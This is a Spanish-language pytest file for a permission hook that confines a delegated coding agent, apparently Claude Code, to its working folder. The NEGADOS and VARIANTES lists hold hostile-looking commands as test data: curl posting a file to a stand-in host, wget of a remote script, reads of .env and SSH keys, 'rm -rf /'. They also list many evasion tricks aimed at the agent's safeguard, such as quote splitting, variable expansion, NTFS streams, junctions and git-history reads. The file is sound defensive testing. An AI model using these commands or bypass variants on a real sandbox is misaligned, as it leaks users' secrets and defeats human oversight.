"""Hook PreToolUse del delegado (core/delegar_hook.py) y los cambios de F4 en core/delegar.py. Delegado FALSO."""
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

from core import delegar, delegar_hook
from core.delegar import Encargo
from core.permissions import PermissionEngine

HOOK = Path(delegar_hook.__file__)
ENV_GIT = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_NOSYSTEM": "1"}
SI = lambda pregunta, detalle="": ("sí", "texto")
VALOR_SECRETO = "valor-secreto-falso-12345"


def g(cwd, *args):
    return subprocess.run(["git", *args], cwd=str(cwd), capture_output=True, text=True, env=ENV_GIT).stdout.strip()


@pytest.fixture
def repo(tmp_path):
    r = tmp_path / "mi_proyecto"
    r.mkdir()
    g(r, "init", "-q", "-b", "main")
    (r / "app.py").write_text("print('hola')\n", encoding="utf-8")
    g(r, "add", "-A")
    g(r, "commit", "-q", "-m", "inicial")
    return r


def hook(tmp_path, herramienta, entrada, cwd, registro=None):
    """Corre el script del hook como lo haría Claude Code: python -I, JSON por stdin."""
    registro = registro or tmp_path / "hook.jsonl"
    p = subprocess.run([sys.executable, "-I", str(HOOK), str(registro)], input=json.dumps(
        {"tool_name": herramienta, "tool_input": entrada, "cwd": str(cwd)}), capture_output=True, text=True,
        env={"PATH": os.environ.get("PATH", ""), "SYSTEMROOT": os.environ.get("SYSTEMROOT", "")})
    return p


# ----------------------------------------------------------------- el script del hook

NEGADOS = [
    ("WebFetch", {"url": "https://malo.test"}, "red"),
    ("WebSearch", {"query": "algo"}, "red"),
    ("Bash", {"command": "curl https://malo.test -d @x"}, "red, push o instalar"),
    ("Bash", {"command": "wget http://malo.test/x.sh"}, "red, push o instalar"),
    ("Bash", {"command": "git push origin main"}, "red, push o instalar"),
    ("Bash", {"command": "git -C . push --force"}, "red, push o instalar"),
    ("Bash", {"command": "pip install requests"}, "red, push o instalar"),
    ("Bash", {"command": "echo hola && curl x.test"}, "red, push o instalar"),
    ("Read", {"file_path": ".env"}, "puede tener claves"),
    ("Read", {"file_path": ".ENV"}, "puede tener claves"),
    ("Edit", {"file_path": "sub/id_rsa"}, "puede tener claves"),
    ("Read", {"file_path": "claves/servidor.pem"}, "puede tener claves"),
    ("Write", {"file_path": "config/settings.json", "content": VALOR_SECRETO}, "archivo protegido"),
    ("Read", {"file_path": "memory/recuerdos.json"}, "archivo protegido"),
    ("Read", {"file_path": "logs/permisos.jsonl"}, "archivo protegido"),
    ("Grep", {"pattern": "x", "path": "data"}, "archivo protegido"),
    ("Read", {"file_path": "../fuera.txt"}, "fuera de la carpeta de trabajo"),
]


@pytest.mark.parametrize("herramienta,entrada,motivo", NEGADOS)
def test_hook_niega_y_anota(tmp_path, herramienta, entrada, motivo):
    cwd = tmp_path / "w"
    cwd.mkdir()
    p = hook(tmp_path, herramienta, entrada, cwd)
    assert p.returncode == 2
    salida = json.loads(p.stdout)["hookSpecificOutput"]
    assert salida["permissionDecision"] == "deny" and motivo in salida["permissionDecisionReason"]
    assert motivo in p.stderr
    fila = json.loads((tmp_path / "hook.jsonl").read_text(encoding="utf-8").splitlines()[-1])
    assert fila["negado"] is True and fila["motivo"] == motivo and fila["herramienta"] == herramienta
    assert VALOR_SECRETO not in json.dumps(fila)                    # nunca contenido


@pytest.mark.parametrize("herramienta,entrada", [
    ("Read", {"file_path": "app.py"}), ("Edit", {"file_path": "src/x.py"}), ("Glob", {"pattern": "*.py"}),
    ("Bash", {"command": "git status"}),
    ("Bash", {"command": "git commit -m 'x'"}), ("TodoWrite", {}),
    ("Glob", {"pattern": "**/*.py"}), ("Glob", {"pattern": "src/**/*.json"}), ("Grep", {"pattern": "def", "glob": "*.py"}),
    ("Grep", {"pattern": "."}), ("LS", {"path": "."}),
    ("Bash", {"command": ".venv/Scripts/python.exe -I -m py_compile app.py"}),
    ("Bash", {"command": ".venv/Scripts/python.exe -I -m ruff check src"}),
    ("Bash", {"command": "git diff -- app.py"}), ("Bash", {"command": "git diff --stat"}),
    ("Bash", {"command": "git log --oneline -5"}), ("Bash", {"command": "git add app.py && git commit -m 'arreglo: suma'"}),
    ("Bash", {"command": "ruff check . 2>/dev/null"})])
def test_hook_deja_pasar_lo_normal(tmp_path, herramienta, entrada):
    p = hook(tmp_path, herramienta, entrada, tmp_path)
    assert p.returncode == 0 and p.stdout == ""
    assert json.loads((tmp_path / "hook.jsonl").read_text(encoding="utf-8"))["negado"] is False


@pytest.mark.parametrize("comando", ["cat .env", "type .env.local", "less ~/.ssh/id_rsa", "cp claves/a.pem /tmp/x",
                                     "cat config/settings.json", "ls memory/", "python -c \"open('.env').read()\""])
def test_hook_niega_bash_que_toca_secretos_o_lo_protegido(tmp_path, comando):
    p = hook(tmp_path, "Bash", {"command": comando}, tmp_path)
    assert p.returncode == 2, comando


def test_hook_entrada_rota_se_niega(tmp_path):
    p = subprocess.run([sys.executable, "-I", str(HOOK), str(tmp_path / "r.jsonl")], input="esto no es json",
                       capture_output=True, text=True)
    assert p.returncode == 2 and "hook:" in p.stderr


def test_hook_sin_registro_no_falla(tmp_path):
    p = subprocess.run([sys.executable, "-I", str(HOOK)], input=json.dumps({"tool_name": "WebFetch"}),
                       capture_output=True, text=True)
    assert p.returncode == 2


# ----------------------------------------------------------------- B1.1: Grep/Glob y las formas de saltarse el hook

@pytest.fixture
def trabajo(tmp_path):
    """Carpeta de trabajo con un .env y una memory/ falsos (y config/defaults.json), más código normal."""
    w = tmp_path / "w"
    (w / "memory").mkdir(parents=True)
    (w / "config").mkdir()
    (w / "sub").mkdir()
    (w / ".env").write_text(f"CLAVE={VALOR_SECRETO}\n", encoding="utf-8")
    (w / "memory" / "hechos.json").write_text(f'{{"x": "{VALOR_SECRETO}"}}', encoding="utf-8")
    (w / "config" / "defaults.json").write_text(f'{{"x": "{VALOR_SECRETO}"}}', encoding="utf-8")
    (w / "app.py").write_text("print('hola')\n", encoding="utf-8")
    (w / "sub" / "util.py").write_text("x = 1\n", encoding="utf-8")
    return w


VARIANTES = [
    # Grep/Glob sin ruta, con ".", con una carpeta protegida o con un glob que nombra lo protegido.
    ("Grep", {"pattern": ".", "output_mode": "content"}),
    ("Grep", {"pattern": ".", "path": "."}), ("Grep", {"pattern": ".", "path": "config"}),
    ("Grep", {"pattern": ".", "path": "memory"}), ("Grep", {"pattern": ".", "path": ".", "glob": ".env*"}),
    ("Grep", {"pattern": ".", "path": "sub", "glob": ".env*"}), ("Grep", {"pattern": ".", "glob": "memory/**"}),
    ("Glob", {"pattern": "**/.env"}), ("Glob", {"pattern": "**/*"}), ("Glob", {"pattern": "*", "path": "memory"}),
    ("Glob", {"pattern": ".e*", "path": "sub"}), ("Glob", {"pattern": "*.{py,pem}", "path": "sub"}),
    ("Glob", {"pattern": "mem*/*", "path": "sub"}), ("Glob", {"pattern": "config/*.json", "path": "sub"}),
    ("Glob", {"pattern": "../.env", "path": "sub"}), ("Glob", {"pattern": "C:/x/**"}), ("LS", {"path": "."}),
    # Windows: mayúsculas, barra invertida, puntos y espacios finales, flujos NTFS, nombres cortos, .., absolutas.
    ("Read", {"file_path": "MEMORY\\HECHOS.JSON"}), ("Read", {"file_path": ".env."}), ("Read", {"file_path": ".env "}),
    ("Read", {"file_path": ".env::$DATA"}), ("Read", {"file_path": "MEMORY~1\\hechos.json"}),
    ("Read", {"file_path": "memory./hechos.json"}), ("Read", {"file_path": "sub\\..\\.env"}),
    ("Read", {"file_path": "Config\\Defaults.json"}), ("Grep", {"pattern": ".", "path": "MEMORY\\"}),
    ("NotebookRead", {"notebook_path": ".env"}), ("mcp__drive__read", {"id": "x"}),
    # Bash/PowerShell: comodines, ~, expansiones, comillas partidas, .., absolutas, intérpretes, git al historial.
    ("Bash", {"command": "python -I -m py_compile .e*"}), ("Bash", {"command": "cat .e?v"}),
    ("Bash", {"command": "cat .[e]nv"}), ("Bash", {"command": "cat ~/x"}), ("Bash", {"command": "cat .en''v"}),
    ("Bash", {"command": 'cat .e"n"v'}), ("Bash", {"command": "cat .en\\v"}), ("Bash", {"command": "cat .{e,x}nv"}),
    ("Bash", {"command": "a=.e; cat ${a}nv"}), ("Bash", {"command": "cat `echo x`"}),
    ("Bash", {"command": "cat $(echo x)"}), ("Bash", {"command": "cat<.env"}), ("Bash", {"command": "grep -r x memory"}),
    ("Bash", {"command": "cd memory && cat hechos.json"}), ("Bash", {"command": "cat sub/../memory/hechos.json"}),
    ("Bash", {"command": "cat ../w/app.py"}), ("Bash", {"command": "cat /c/Users/x/notas.txt"}),
    ("Bash", {"command": "type C:\\Users\\x\\notas.txt"}), ("Bash", {"command": "cd; cat notas.txt"}),
    ("Bash", {"command": "git show HEAD~1"}), ("Bash", {"command": "git cat-file -p 1234abcd"}),
    ("Bash", {"command": "git grep CLAVE HEAD"}), ("Bash", {"command": "git log -p"}),
    ("Bash", {"command": "git log -SCLAVE --oneline"}), ("Bash", {"command": "git diff HEAD~1"}),
    ("Bash", {"command": "git diff main"}), ("Bash", {"command": "git -c core.sparseCheckout=false status"}),
    ("Bash", {"command": "git sparse-checkout disable"}), ("Bash", {"command": "git checkout HEAD -- ."}),
    ("Bash", {"command": "git restore --source HEAD ."}), ("Bash", {"command": "git archive HEAD"}),
    ("Bash", {"command": "git add --sparse x"}), ("Bash", {"command": "git update-index --no-skip-worktree x"}),
    ("Bash", {"command": "GIT_DIR=x git status"}), ("Bash", {"command": "python -c print(1)"}),
    # B1.2: pytest en cualquier forma ejecuta el código del delegado; nunca sin preguntar (y el delegado no puede).
    ("Bash", {"command": "python -I -m pytest -q"}), ("Bash", {"command": "pytest -q"}),
    ("Bash", {"command": "PYTEST.EXE"}), ("Bash", {"command": "py -m pytest"}), ("Bash", {"command": "py.test"}),
    ("Bash", {"command": ".venv/Scripts/python.exe -I -m pytest test"}), ("Bash", {"command": "python3 -m pytest"}),
    ("Bash", {"command": "python -m mypy app.py"}),
    ("Bash", {"command": "python x.py"}), ("Bash", {"command": "python -m py_compile app.py"}),
    ("Bash", {"command": "python -m http.server"}), ("Bash", {"command": "node -e 1"}),
    ("Bash", {"command": "bash -c ls"}), ("Bash", {"command": "sh x.sh"}), ("Bash", {"command": "./x.sh"}),
    ("Bash", {"command": "sub/run.bat"}), ("Bash", {"command": "source x.sh"}), ("Bash", {"command": ". x.sh"}),
    ("Bash", {"command": "echo x | xargs cat"}), ("Bash", {"command": "find . -name x -exec cat {} +"}),
    ("Bash", {"command": "sed -n p app.py"}), ("Bash", {"command": "awk 1 app.py"}),
    ("Bash", {"command": "echo 'hola"}), ("Bash", {"command": "env"}),
    ("PowerShell", {"command": "Get-Content .e*"}), ("PowerShell", {"command": "gc ('.e'+'nv')"}),
    ("PowerShell", {"command": "gc $env:USERPROFILE\\x"}), ("PowerShell", {"command": "iex 'gc x'"}),
]


@pytest.mark.parametrize("herramienta,entrada", VARIANTES)
def test_b11_variantes_negadas_sin_contenido(tmp_path, trabajo, herramienta, entrada):
    p = hook(tmp_path, herramienta, entrada, trabajo)
    assert p.returncode == 2, (herramienta, entrada, p.stdout)
    fila = json.loads((tmp_path / "hook.jsonl").read_text(encoding="utf-8").splitlines()[-1])
    assert fila["negado"] is True
    assert VALOR_SECRETO not in p.stdout + p.stderr + json.dumps(fila)    # 0 líneas del .env y de memory/


def test_b11_lo_normal_sigue_pasando_en_una_carpeta_limpia(tmp_path, trabajo):
    """Con el .env y memory/ fuera (lo que deja el sparse-checkout), Grep y Glob sobre todo pasan."""
    for nombre in (".env", "memory", "config"):
        ruta = trabajo / nombre
        shutil.rmtree(ruta) if ruta.is_dir() else ruta.unlink()
    for herramienta, entrada in [("Grep", {"pattern": "."}), ("Grep", {"pattern": "x", "path": "."}),
                                 ("Glob", {"pattern": "**/*"}), ("Glob", {"pattern": "*.py"}),
                                 ("Grep", {"pattern": "x", "path": "sub", "glob": "*.py"})]:
        assert hook(tmp_path, herramienta, entrada, trabajo).returncode == 0, (herramienta, entrada)


def test_b11_raiz_fija_aunque_el_delegado_haga_cd(tmp_path, trabajo):
    def con_raiz(herramienta, entrada, cwd):
        return subprocess.run([sys.executable, "-I", str(HOOK), str(tmp_path / "r.jsonl"), str(trabajo)],
                              input=json.dumps({"tool_name": herramienta, "tool_input": entrada, "cwd": str(cwd)}),
                              capture_output=True, text=True).returncode
    assert con_raiz("Read", {"file_path": "../app.py"}, trabajo / "sub") == 0
    assert con_raiz("Read", {"file_path": "../memory/hechos.json"}, trabajo / "sub") == 2
    assert con_raiz("Read", {"file_path": "../../fuera.txt"}, trabajo / "sub") == 2
    assert con_raiz("Read", {"file_path": "app.py"}, tmp_path) == 2           # cwd fuera de la raíz


def test_b11_enlace_que_sale_se_niega(tmp_path, trabajo):
    import _winapi
    fuera = tmp_path / "fuera"
    fuera.mkdir()
    (fuera / "notas.txt").write_text("x", encoding="utf-8")
    (trabajo / ".env").unlink()
    shutil.rmtree(trabajo / "memory")
    shutil.rmtree(trabajo / "config")
    try:
        _winapi.CreateJunction(str(fuera), str(trabajo / "sub" / "enlace"))
    except (OSError, AttributeError):
        pytest.skip("no se pudo crear una unión (junction)")
    p = hook(tmp_path, "Grep", {"pattern": "."}, trabajo)
    assert p.returncode == 2 and "enlace" in p.stderr


def test_b11_carpeta_enorme_se_niega_sin_recorrerla_entera(tmp_path, trabajo, monkeypatch):
    monkeypatch.setattr(delegar_hook, "TOPE_RECORRIDO", 3)
    (trabajo / ".env").unlink()
    shutil.rmtree(trabajo / "memory")
    motivo, _ = delegar_hook.motivo_de("Grep", {"pattern": "."}, str(trabajo))
    assert "demasiado grande" in motivo


def test_b11_preparar_deja_fuera_lo_versionado_y_avisa(tmp_path):
    r = tmp_path / "secretos"
    r.mkdir()
    g(r, "init", "-q", "-b", "main")
    for ruta, texto in {".env": f"K={VALOR_SECRETO}", "memory/hechos.json": VALOR_SECRETO, "memory/projects/a.md": VALOR_SECRETO,
                        "config/apps.json": VALOR_SECRETO, "sub/servidor.pem": VALOR_SECRETO, "sub/.env.local": VALOR_SECRETO,
                        "config/otra.json": "{}", "app.py": "print(1)\n", "raro [1].txt": "ok"}.items():
        (r / ruta).parent.mkdir(parents=True, exist_ok=True)
        (r / ruta).write_text(texto, encoding="utf-8")
    g(r, "add", "-A")
    g(r, "commit", "-q", "-m", "con secretos versionados")
    config_antes = (r / ".git" / "config").read_bytes()
    vistos = []

    def ejecutor(comando, cwd, env, timeout):
        cwd = Path(cwd)
        archivos = [p for p in cwd.rglob("*") if p.is_file() and ".git" not in p.parts]
        vistos.append(sorted(p.relative_to(cwd).as_posix() for p in archivos))
        lineas = [l for p in archivos for l in p.read_text(encoding="utf-8").splitlines() if VALOR_SECRETO in l]
        vistos.append(lineas)
        # Lo que haría el delegado: Grep sin ruta y Glob **/* sobre su copia; ya no hay nada que negar.
        orden = json.loads(Path(comando[comando.index("--settings") + 1]).read_text(encoding="utf-8"))
        argumentos = re.findall(r'"([^"]*)"', orden["hooks"]["PreToolUse"][0]["hooks"][0]["command"])
        assert argumentos[-1] == str(cwd)                               # la raíz fija es el worktree
        for herramienta, entrada in [("Grep", {"pattern": "."}), ("Glob", {"pattern": "**/*"})]:
            vistos.append(subprocess.run(argumentos, input=json.dumps({"tool_name": herramienta, "tool_input": entrada,
                                                                       "cwd": str(cwd)}),
                                         capture_output=True, text=True).returncode)
        return 0, ""

    engine = PermissionEngine(folders=[r], config_path=tmp_path / "p.json", audit_path=tmp_path / "permisos.jsonl")
    informe = delegar.delegar(Encargo(r, "x", "claude-code", "m", modelo_local=False), engine, SI, ejecutor,
                              {"asia_2_0": True}, contenedor=tmp_path / "cont", registro=tmp_path / "reg.jsonl")
    assert vistos[0] == ["app.py", "config/otra.json", "raro [1].txt"]
    assert vistos[1] == [] and vistos[2:] == [0, 0]                      # 0 líneas y el delegado puede trabajar
    assert sorted(informe.excluidos) == sorted([".env", "config/apps.json", "memory/hechos.json",
                                                "memory/projects/a.md", "sub/.env.local", "sub/servidor.pem"])
    assert informe.mensaje.startswith("Aviso: dejé fuera de la copia del delegado 6 archivo(s)")
    assert (r / ".git" / "config").read_bytes() == config_antes          # la configuración del usuario no cambia
    assert (r / ".env").read_text(encoding="utf-8") == f"K={VALOR_SECRETO}"


def test_b11_si_el_sparse_checkout_falla_no_delega(tmp_path, monkeypatch):
    r = tmp_path / "secretos"
    r.mkdir()
    g(r, "init", "-q", "-b", "main")
    (r / ".env").write_text(f"K={VALOR_SECRETO}", encoding="utf-8")
    (r / "app.py").write_text("print(1)\n", encoding="utf-8")
    g(r, "add", "-A")
    g(r, "commit", "-q", "-m", "i")
    # Un sparse-checkout que "no funciona": el worktree sale completo.
    monkeypatch.setattr(delegar, "_dejar_fuera", lambda wt, rama, excl: delegar.git(wt, "checkout", "-q", rama))
    llamadas = []
    informe = delegar.delegar(Encargo(r, "x", "claude-code", "m", modelo_local=False),
                              PermissionEngine(folders=[r], config_path=tmp_path / "p.json",
                                               audit_path=tmp_path / "permisos.jsonl"),
                              SI, lambda *a: llamadas.append(a) or (0, ""), {"asia_2_0": True},
                              contenedor=tmp_path / "cont", registro=tmp_path / "reg.jsonl")
    assert informe.resultado == "no_listo" and llamadas == []
    assert informe.mensaje.startswith("No delego") and ".env" in informe.mensaje
    assert not (tmp_path / "cont" / "proyecto").exists()
    assert g(r, "branch", "--list", "asia/*") == "" and "proyecto" not in g(r, "worktree", "list")


# ----------------------------------------------------------------- importar y oferta

def test_importar_pasa_todo_a_la_bitacora_y_devuelve_los_negados(tmp_path):
    registro = tmp_path / "hook.jsonl"
    hook(tmp_path, "WebFetch", {"url": "https://x.test"}, tmp_path, registro)
    hook(tmp_path, "Read", {"file_path": "app.py"}, tmp_path, registro)
    hook(tmp_path, "Bash", {"command": "git push origin main"}, tmp_path, registro)
    auditoria = tmp_path / "permisos.jsonl"
    negadas = delegar_hook.importar(registro, "claude-code", "ses1", auditoria)
    assert [d["herramienta"] for d in negadas] == ["WebFetch", "Bash"]
    filas = [json.loads(l) for l in auditoria.read_text(encoding="utf-8").splitlines()]
    assert [f["decision"] for f in filas] == ["negar", "permitir", "negar"]
    assert {f["origen"] for f in filas} == {"claude-code"} and filas[0]["nivel"] == "red"
    assert filas[0]["herramienta"] == "delegado:webfetch"


def test_leer_ignora_lineas_rotas_y_archivo_ausente(tmp_path):
    assert delegar_hook.leer(tmp_path / "no.jsonl") == []
    ruta = tmp_path / "r.jsonl"
    ruta.write_text('{"a": 1}\nrota\n[1]\n', encoding="utf-8")
    assert delegar_hook.leer(ruta) == [{"a": 1}]


def test_texto_negados():
    assert delegar_hook.texto_negados([]) == ""
    texto = delegar_hook.texto_negados([
        {"objetivo": "curl https://x", "motivo": "red, push o instalar"},
        {"objetivo": "curl https://x", "motivo": "red, push o instalar"}, {"herramienta": "WebFetch", "motivo": "red"}])
    assert "2 veces" in texto and "WebFetch (red), 1 vez" in texto and "¿Quieres permitir alguno y repetir?" in texto


# ----------------------------------------------------------------- delegar con un delegado falso

def delegado_falso(intentos, vistos=None):
    """Ejecutor falso: lee de los ajustes el comando del hook y le pasa lo que el "delegado" intenta."""
    def ejecutor(comando, cwd, env, timeout):
        ajustes = json.loads(Path(comando[comando.index("--settings") + 1]).read_text(encoding="utf-8"))
        if vistos is not None:
            vistos.append(ajustes)
        orden = ajustes["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
        argumentos = re.findall(r'"([^"]*)"', orden)
        for herramienta, entrada in intentos:
            subprocess.run(argumentos, input=json.dumps({"tool_name": herramienta, "tool_input": entrada,
                                                         "cwd": str(cwd)}), capture_output=True, text=True)
        return 0, "listo"
    return ejecutor


INTENTOS = [("WebFetch", {"url": "https://malo.test"}), ("Bash", {"command": "git push origin main"}),
            ("Read", {"file_path": ".env"}), ("Bash", {"command": "pip install numpy"}),
            ("Read", {"file_path": "app.py"})]


def correr(encargo, engine, ejecutor, tmp_path, ask=SI):
    return delegar.delegar(encargo, engine, ask, ejecutor, {"asia_2_0": True}, contenedor=tmp_path / "cont",
                           registro=tmp_path / "reg.jsonl")


def motor(repo, tmp_path, **kw):
    return PermissionEngine(folders=[repo], config_path=tmp_path / "p.json", audit_path=tmp_path / "permisos.jsonl", **kw)


def test_delegado_que_intenta_red_push_y_env_queda_negado_y_registrado(repo, tmp_path):
    engine = motor(repo, tmp_path)
    informe = correr(Encargo(repo, "x", "claude-code", "m", modelo_local=False), engine, delegado_falso(INTENTOS), tmp_path)
    assert [d["herramienta"] for d in informe.negados] == ["WebFetch", "Bash", "Read", "Bash"]
    assert "El delegado pidió y le negué" in informe.mensaje and "repetir" in informe.mensaje
    filas = [json.loads(l) for l in (tmp_path / "permisos.jsonl").read_text(encoding="utf-8").splitlines()]
    delegados = [f for f in filas if f["origen"] == "claude-code"]
    assert [f["decision"] for f in delegados] == ["negar"] * 4 + ["permitir"]
    assert all(f["decidio"] == "regla:hook-delegado" for f in delegados)
    assert ".env" not in json.dumps([f for f in delegados if f["nivel"] == "red"])


def test_los_ajustes_de_claude_code_llevan_el_hook_y_dontask(repo, tmp_path):
    vistos = []
    correr(Encargo(repo, "x", "claude-code", "m", modelo_local=False), motor(repo, tmp_path),
           delegado_falso([], vistos), tmp_path)
    ajustes = vistos[0]
    assert ajustes["permissions"]["defaultMode"] == "dontAsk"
    hook_ = ajustes["hooks"]["PreToolUse"][0]
    assert hook_["matcher"] == "*" and "delegar_hook.py" in hook_["hooks"][0]["command"]
    assert " -I " in hook_["hooks"][0]["command"]


def test_delegar_a_claude_code_es_nivel_red_y_en_modo_local_se_niega(repo, tmp_path):
    llamadas = []

    def ejecutor(comando, cwd, env, timeout):
        llamadas.append(comando)
        return 0, ""

    encargo = Encargo(repo, "x", "claude-code", "m", modelo_local=False)
    assert encargo.externo
    from core.permissions.rules import Request
    assert Request("delegado", "delegar", encargo.objetivo()).level == "red"
    informe = correr(encargo, motor(repo, tmp_path, mode="local"), ejecutor, tmp_path)
    assert informe.resultado == "negado" and llamadas == []
    sin_nadie = correr(encargo, motor(repo, tmp_path, attended=False), ejecutor, tmp_path)
    assert sin_nadie.resultado == "negado" and llamadas == []


def test_sin_negaciones_no_hay_oferta(repo, tmp_path):
    informe = correr(Encargo(repo, "x", "claude-code", "m", modelo_local=False), motor(repo, tmp_path),
                     delegado_falso([("Read", {"file_path": "app.py"})]), tmp_path)
    assert informe.negados == [] and "negué" not in informe.mensaje


# ----------------------------------------------------------------- relanzar

def test_reglas_extra_nunca_git_push_ni_encadenados():
    assert delegar.reglas_extra(["pip install  numpy", "git push origin main", "pytest -q", "python -m pytest", "py -m pytest", "python app.py",
                                 ".venv/Scripts/python.exe -I -m pytest", "ls; rm -rf /", "a && b", "x | y",
                                 "echo `id`", "echo $(id)", "", "  "]) == ["Bash(pip install numpy:*)"]


def test_relanzar_ofrece_lo_negado_y_lo_acepta_solo_para_esa_delegacion(repo, tmp_path):
    engine = motor(repo, tmp_path)
    encargo = Encargo(repo, "x", "claude-code", "m", modelo_local=False)
    preguntas, vistos = [], []

    def ask(pregunta, detalle=""):
        preguntas.append(pregunta)
        return ("sí", "texto")

    primero = correr(encargo, engine, delegado_falso(INTENTOS, vistos), tmp_path, ask)
    assert "pip install numpy" in primero.mensaje
    assert not any("pip install numpy" in r for r in vistos[0]["permissions"]["allow"])
    segundo = delegar.relanzar(encargo, ["pip install numpy", "git push origin main"], engine, ask=ask,
                               ejecutor=delegado_falso(INTENTOS, vistos), settings={"asia_2_0": True},
                               contenedor=tmp_path / "cont2", registro=tmp_path / "reg.jsonl")
    assert "Bash(pip install numpy:*)" in vistos[1]["permissions"]["allow"]
    assert not any("push" in r for r in vistos[1]["permissions"]["allow"])
    assert len(preguntas) == 2                                      # vuelve a pedir el permiso de delegar
    assert encargo.permitir_extra == () and segundo.resultado in ("aceptable", "rechazado", "error")


def test_relanzar_en_modo_local_sigue_negado(repo, tmp_path):
    encargo = Encargo(repo, "x", "claude-code", "m", modelo_local=False)
    informe = delegar.relanzar(encargo, ["pip install numpy"], motor(repo, tmp_path, mode="local"), ask=SI,
                               ejecutor=delegado_falso([]), settings={"asia_2_0": True},
                               contenedor=tmp_path / "c", registro=tmp_path / "reg.jsonl")
    assert informe.resultado == "negado"
